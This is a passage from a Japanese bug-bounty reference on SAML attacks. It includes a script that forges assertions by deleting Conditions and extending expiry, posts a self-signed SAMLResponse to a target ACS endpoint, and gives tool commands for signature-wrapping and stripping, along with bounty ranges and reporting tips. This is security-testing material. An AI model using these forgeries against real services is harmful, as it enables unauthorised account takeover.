# signxml ライブラリで署名
pip install signxml lxml

python3 -c "
from signxml import XMLSigner
from lxml import etree
import base64

# SAMLResponse XML を構築して署名
# (Golden SAML セクションのスクリプトを使用)
" > self_signed_saml.txt

curl -X POST "https://app.example.com/saml/acs" \
  -d "SAMLResponse=$(cat self_signed_saml.txt)"
```

### Phase 8: Conditions/Time の改竄

```bash
# NotOnOrAfter を遠い未来に設定
# NotBefore を過去に設定
# AudienceRestriction を削除
# Recipient を変更
# InResponseTo を削除/変更

python3 -c "
from lxml import etree
import base64, sys

b64 = sys.argv[1]
root = etree.fromstring(base64.b64decode(b64))

ns = {'saml': 'urn:oasis:names:tc:SAML:2.0:assertion'}

# Conditions を削除
for cond in root.findall('.//saml:Conditions', ns):
    cond.getparent().remove(cond)

# SubjectConfirmationData の NotOnOrAfter を遠い未来に
for scd in root.findall('.//saml:SubjectConfirmationData', ns):
    scd.set('NotOnOrAfter', '2099-12-31T23:59:59Z')

print(base64.b64encode(etree.tostring(root)).decode())
" "$SAML_RESPONSE_B64"
```

---

## 9. ツール

### SAML Raider (Burp Suite 拡張)

```
機能:
- SAMLResponse の自動デコード/表示
- XSW 8パターンの自動適用
- 署名の削除/再署名
- 証明書の差し替え
- Assertion の編集

インストール:
Burp Suite → Extender → BApp Store → "SAML Raider"
```

### SAMLExtractor

```bash
# SAML エンドポイントの自動発見
# https://github.com/fadyosman/SAMLExtractor
python3 SAMLExtractor.py -u "https://target.com" \
  --crawl --depth 3
```

### 手動テスト用ワンライナー

```bash
# SAMLResponse の Base64 デコード → 整形表示
echo "$B64" | base64 -d | xmllint --format -

# SAMLResponse の編集 → Base64 再エンコード → URL エンコード
cat modified.xml | base64 -w0 | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.read()))"

# SAMLResponse から NameID を抽出
echo "$B64" | base64 -d | xmllint --xpath "//*[local-name()='NameID']/text()" -

# SAMLResponse から署名アルゴリズムを確認
echo "$B64" | base64 -d | xmllint --xpath "//*[local-name()='SignatureMethod']/@Algorithm" -

# SAMLResponse の署名検証 (xmlsec1)
xmlsec1 --verify --pubkey-cert-pem idp_cert.pem --id-attr:ID Assertion saml_response.xml
```

---

## 10. 報奨金レンジ

| 脆弱性 | 影響 | 想定報奨金 |
|--------|------|-----------|
| XSW による任意ユーザー認証バイパス | 全アカウント乗っ取り | $10,000 - $50,000+ |
| パーサー差異による認証バイパス | 全アカウント乗っ取り | $10,000 - $50,000+ |
| 署名検証スキップ (署名削除) | 全アカウント乗っ取り | $10,000 - $50,000+ |
| コメントインジェクションによる NameID 改竄 | 特定アカウント乗っ取り | $5,000 - $25,000 |
| 自前証明書での署名受理 (鍵 Pinning なし) | 全アカウント乗っ取り | $5,000 - $30,000 |
| XXE via SAMLResponse | SSRF / ファイル読み取り | $3,000 - $15,000 |
| Conditions バイパス (時刻/Audience) | セッション再利用 | $1,000 - $5,000 |
| SAML メタデータの書き換え | IdP 偽装 | $5,000 - $20,000 |
| Golden SAML (IdP 鍵漏洩が前提) | 全 SP のアカウント乗っ取り | $15,000 - $50,000+ |

### レポートのコツ

```
1. 認証バイパスの影響範囲を明示
   "この脆弱性により、攻撃者は SAML SSO を利用する全ユーザー
    (管理者含む) として任意のアカウントにログイン可能です"

2. 前提条件を明確に
   - 有効なユーザーの SAMLResponse が必要か (パーサー差異, XSW)
   - 追加の条件は不要か (署名削除)
   - IdP の鍵が必要か (Golden SAML)

3. 影響を受けるサービスを列挙
   SAML SSO は複数サービスで共有されることが多いため、
   1つの SP での脆弱性が全連携サービスに波及する可能性を言及

4. CVE 番号を引用
   同じライブラリの既知 CVE (ruby-saml CVE-2025-25291 等) を
   引用して、脆弱性の信頼性と深刻度を補強
```

---

## 関連リファレンス

- `references/attack_patterns/oauth_jwt_patterns.md` - OAuth/JWT 攻撃パターン
- `references/attack_patterns/parser_differential_patterns.md` - パーサー差異攻撃全般
- `references/attack_patterns/authz_bypass_patterns.md` - 認可バイパスパターン
- `references/app_archetypes/saas_multi_tenant.md` - SaaS マルチテナント (SAML SSO 連携)
